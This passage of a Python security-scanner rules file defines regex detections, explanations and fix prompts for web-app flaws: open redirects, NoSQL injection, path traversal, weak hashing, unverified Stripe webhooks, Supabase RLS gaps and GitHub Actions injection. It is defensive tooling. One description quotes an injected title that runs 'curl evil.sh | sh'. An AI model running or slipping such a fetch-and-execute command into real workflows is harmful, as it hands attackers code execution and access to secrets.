        severity="medium",
        pattern=re.compile(
            r"\b(?:res\.redirect|NextResponse\.redirect|redirect)\(\s*"
            r"(?:req\.(?:query|body|params)\b|request\.args\b|searchParams\.get\()"
        ),
        description=(
            "The app redirects to wherever a request parameter says. Phishers use this "
            "to send people a link on your trusted domain that lands them on a fake "
            "login page."
        ),
        fix_prompt=(
            "{path} line {line} redirects to a URL taken from the request. Only allow "
            "relative paths on my own site (starting with a single '/'), or an explicit "
            "list of allowed destinations, and fall back to the home page otherwise."
        ),
        extensions=JS_PY,
    ),
    Rule(
        id="nosql-injection",
        title="Database query built straight from the request",
        severity="medium",
        pattern=re.compile(
            r"\.(?:find|findOne|updateOne|updateMany|deleteOne|deleteMany|findOneAndUpdate)\(\s*"
            r"req\.(?:body|query)\s*[,)]"
        ),
        description=(
            "A MongoDB-style query is the request body itself. Someone can send an "
            "operator such as $ne or $gt instead of a value and match records they "
            "shouldn't — including logging in without the password."
        ),
        fix_prompt=(
            "{path} line {line} passes the request body or query straight into a "
            "database query. Build the filter from named fields I expect, check each is "
            "a plain string or number (reject objects), and use a schema validator such "
            "as zod for the request."
        ),
        extensions=JS,
    ),
    Rule(
        id="path-traversal",
        title="File path taken from the request",
        severity="medium",
        pattern=re.compile(
            r"\b(?:readFile(?:Sync)?|createReadStream|sendFile|send_file|path\.join|os\.path\.join)\([^)\n]*"
            r"(?:req\.(?:query|params|body)\b|request\.args\b)"
        ),
        description=(
            "A file is read or sent using a name that comes from the request. With "
            "'../' in it, someone can read files outside the folder you meant — your "
            ".env, your source, the server's own files."
        ),
        fix_prompt=(
            "{path} line {line} builds a file path from request input. Look the file up "
            "by an id in a list I control, or strip it to a bare filename, resolve the "
            "full path and refuse anything that isn't inside the intended folder."
        ),
        extensions=JS_PY,
    ),
    Rule(
        id="insecure-random-secret",
        title="Guessable random number used for a secret",
        severity="medium",
        pattern=re.compile(
            r"(?i:token|secret|password|passcode|otp|api_?key|nonce|reset_?code|invite_?code)"
            r"[^\n]{0,60}(?:Math\.random\(\)|\brandom\.(?:random|randint|choice|choices)\()"
        ),
        description=(
            "A token, password or code is made with Math.random() or Python's random "
            "module. Those are predictable: someone who sees a few values can work out "
            "the next ones."
        ),
        fix_prompt=(
            "{path} line {line} makes a secret value with a non-cryptographic random "
            "generator. Use crypto.randomUUID() or crypto.getRandomValues() in "
            "JavaScript, or the secrets module (secrets.token_urlsafe) in Python."
        ),
        extensions=JS_PY,
    ),
    Rule(
        id="weak-password-hash",
        title="Passwords hashed with MD5 or SHA-1",
        severity="high",
        pattern=re.compile(
            r"(?i)(?:\bmd5|\bsha1|createHash\(\s*[\"'](?:md5|sha1)[\"']\s*\))[^\n]{0,40}pass(?:word|wd)?\b"
        ),
        description=(
            "Passwords are hashed with MD5 or SHA-1, which are built to be fast. If your "
            "database leaks, most of those passwords can be recovered in hours."
        ),
        fix_prompt=(
            "{path} line {line} hashes a password with MD5 or SHA-1. Switch to a "
            "password hash: bcrypt or argon2 (argon2-cffi / bcrypt in Python, bcrypt "
            "or argon2 in Node), and re-hash each user's password the next time they "
            "sign in."
        ),
        extensions=JS_PY,
    ),
    Rule(
        id="cookie-flags-weakened",
        title="Session cookie protections turned off",
        severity="low",
        pattern=re.compile(r"\bhttpOnly\s*:\s*false\b|SESSION_COOKIE_(?:SECURE|HTTPONLY)\s*=\s*False"),
        description=(
            "A cookie is set with HttpOnly or Secure turned off. Without HttpOnly any "
            "script on the page — including injected ones — can read the session; "
            "without Secure it can travel over plain HTTP."
        ),
        fix_prompt=(
            "{path} line {line} turns off HttpOnly or Secure on a cookie. Set httpOnly: "
            "true and secure: true (SameSite=Lax or Strict) for session cookies, keeping "
            "them off only for local development if I need that."
        ),
        extensions=JS_PY,
    ),
]

# Repo-level finding produced by the scanner, not by a regex.
ENV_NOT_IGNORED = Rule(
    id="env-file-not-gitignored",
    title=".env file is not protected by .gitignore",
    severity="high",
    pattern=re.compile(r"(?!x)x"),  # never matched directly; produced by the scanner
    description=(
        "Your project has a .env file (where secrets belong) but .gitignore does "
        "not exclude it. That means one 'git push' — by you or your AI tool — "
        "publishes every secret in it."
    ),
    fix_prompt=(
        "My project's {path} file is not covered by .gitignore. Add '.env' and "
        "'.env.*' to .gitignore, then check whether the file was ever committed "
        "(git log --all -- {path}); if it was, remind me to rotate every credential "
        "inside it and rewrite it out of git history."
    ),
)


# Every rule the file scanner can emit, including the three built
# programmatically rather than matched by pattern. Anything that needs to
# reason about the full rule set — the client manifest, the writeup filler —
# reads this, so a new programmatic rule can't be added to one list and
# forgotten in another.
# ----------------------------------------------------------------------
# File-level and repo-level rules (December 2026). Each needs more than one
# line to decide, so the scanner produces them from filechecks.py; the
# patterns they use live here, in the one file the self-scan skips.
# ----------------------------------------------------------------------
_NEVER = re.compile(r"(?!x)x")

STRIPE_WEBHOOK_UNVERIFIED = Rule(
    id="stripe-webhook-unverified",
    title="Stripe webhook doesn't check the signature",
    severity="high",
    pattern=_NEVER,
    description=(
        "This file handles Stripe webhook events, but nothing in it checks Stripe's "
        "signature. Anyone can post a fake 'payment succeeded' event to that URL and "
        "your app will believe it — free upgrades, unpaid orders marked paid. (If the "
        "check lives in another file, add a vibecheck-ignore comment here.)"
    ),
    fix_prompt=(
        "The Stripe webhook handler in {path} (around line {line}) doesn't verify the "
        "Stripe-Signature header. Read the RAW request body, call "
        "stripe.webhooks.constructEvent (Node) or stripe.Webhook.construct_event "
        "(Python) with the signing secret from an environment variable named "
        "STRIPE_WEBHOOK_SECRET, and answer 400 when it throws. Only then act on the "
        "event."
    ),
)

SUPABASE_POLICY_OPEN_WRITE = Rule(
    id="supabase-policy-open-write",
    title="Supabase policy lets anyone change data",
    severity="high",
    pattern=_NEVER,
    description=(
        "A Row Level Security policy allows inserts, updates or deletes for "
        "everyone: its condition is simply 'true'. RLS is on, but this policy opens "
        "the door again for anyone holding the public anon key."
    ),
    fix_prompt=(
        "The policy in {path} (line {line}) uses 'true' as the condition for writing. "
        "Change it so only the owner can write, e.g. using (auth.uid() = user_id) and "
        "with check (auth.uid() = user_id), and limit it to the authenticated role. "
        "Show me the migration before applying it."
    ),
)

SUPABASE_TABLE_WITHOUT_RLS = Rule(
    id="supabase-table-without-rls",
    title="Supabase table created without Row Level Security",
    severity="high",
    pattern=_NEVER,
    description=(
        "A table in your Supabase migrations is created in the public schema, and no "
        "migration turns Row Level Security on for it. Supabase exposes public tables "
        "through its API, so the anon key in your frontend can read and write every "
        "row."
    ),
    fix_prompt=(
        "The table created in {path} (line {line}) never gets Row Level Security. "
        "Write a migration that runs 'alter table ... enable row level security' for "
        "it and adds policies so signed-in users can only reach their own rows. Then "
        "check every other table in supabase/migrations the same way."
    ),
)

GHA_PR_TARGET_CHECKOUT = Rule(
    id="gha-pr-target-checkout",
    title="Workflow runs a stranger's pull request with your secrets",
    severity="high",
    pattern=_NEVER,
    description=(
        "This GitHub Actions workflow runs on pull_request_target — which has your "
        "repository's secrets and write access — and checks out the pull request's "
        "own code. Anyone who opens a pull request can make it run their code with "
        "your secrets."
    ),
    fix_prompt=(
        "The workflow {path} uses pull_request_target and checks out the pull "
        "request's head (line {line}). Switch it to the plain pull_request trigger, or "
        "keep pull_request_target but never check out or run the pull request's code "
        "in it; set 'permissions:' to the least it needs."
    ),
)

GHA_SCRIPT_INJECTION = Rule(
    id="gha-script-injection",
    title="Workflow runs text a stranger wrote",
    severity="high",
    pattern=_NEVER,
    description=(
        "A run: step pastes an issue or pull request title, body, comment or branch "
        "name straight into a shell script. Anyone can write a title like "
        "'\"; curl evil.sh | sh #' and run commands in your CI, with its secrets."
    ),
    fix_prompt=(
        "In {path} line {line}, a run: step uses a ${{{{ github.event... }}}} value that "
        "a stranger controls. Pass it through an environment variable instead (env: "
        "TITLE: ${{{{ github.event.issue.title }}}}) and use \"$TITLE\" in the script, "
        "quoted."
    ),
)

FILE_LEVEL_RULES = [STRIPE_WEBHOOK_UNVERIFIED, SUPABASE_POLICY_OPEN_WRITE, SUPABASE_TABLE_WITHOUT_RLS,
                    GHA_PR_TARGET_CHECKOUT, GHA_SCRIPT_INJECTION]

# What filechecks.py looks for.
STRIPE_EVENT_RE = re.compile(
    r"[\"'](?:checkout\.session\.completed|payment_intent\.succeeded|invoice\.(?:paid|payment_succeeded)"
    r"|customer\.subscription\.(?:created|updated|deleted))[\"']"
)
STRIPE_VERIFY_RE = re.compile(
    r"constructEvent|construct_event|constructEventAsync|verifyHeader|verify_header"
    r"|stripe-signature|Stripe-Signature|STRIPE_WEBHOOK_SECRET|webhookSecret|webhook_secret|endpointSecret|endpoint_secret",
)
SQL_STATEMENT_SPLIT_RE = re.compile(r";")
POLICY_OPEN_WRITE_RE = re.compile(
    r"(?is)\bcreate\s+policy\b.*?\bfor\s+(?:all|insert|update|delete)\b.*?\b(?:using|with\s+check)\s*\(\s*true\s*\)"
)
POLICY_SERVICE_ROLE_RE = re.compile(r"(?i)\bto\s+service_role\b")
CREATE_TABLE_RE = re.compile(
    r"(?i)\bcreate\s+table\s+(?:if\s+not\s+exists\s+)?(?:(\"?[A-Za-z_][\w]*\"?)\.)?(\"?[A-Za-z_][\w]*\"?)"
)
ENABLE_RLS_RE = re.compile(
    r"(?i)\balter\s+table\s+(?:if\s+exists\s+)?(?:only\s+)?(?:(\"?[A-Za-z_][\w]*\"?)\.)?(\"?[A-Za-z_][\w]*\"?)\s+enable\s+row\s+level\s+security"
)
GHA_PR_TARGET_RE = re.compile(r"\bpull_request_target\b")
GHA_HEAD_CHECKOUT_RE = re.compile(
    r"^\s*(?:ref|repository)\s*:\s*[\"']?\$\{\{\s*github\.(?:event\.pull_request\.head\.(?:sha|ref|repo\.full_name)|head_ref)\s*\}\}"
    r"|\bgit\s+(?:fetch|checkout)\b[^\n]*(?:\$\{\{\s*github\.(?:event\.pull_request\.head\.(?:sha|ref)|head_ref)\s*\}\}|refs/pull/)",
    re.MULTILINE,
)
GHA_UNTRUSTED_EXPR_RE = re.compile(
    r"\$\{\{\s*github\.event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.ref|head\.label)"
    r"|comment\.body|review\.body|review_comment\.body|head_commit\.(?:message|author\.name|author\.email)"
    r"|discussion\.(?:title|body)|pages\.[^}]*page_name|commits\.[^}]*message)\s*\}\}"
    r"|\$\{\{\s*github\.head_ref\s*\}\}"
)
GHA_RUN_RE = re.compile(r"^(\s*)(?:-\s+)?run:\s*(.*)$")


ALL_RULES = RULES + [SUPABASE_SERVICE_ROLE, SUPABASE_ANON_INFO, ENV_NOT_IGNORED,
                     INNERHTML_UNTRUSTED] + FILE_LEVEL_RULES
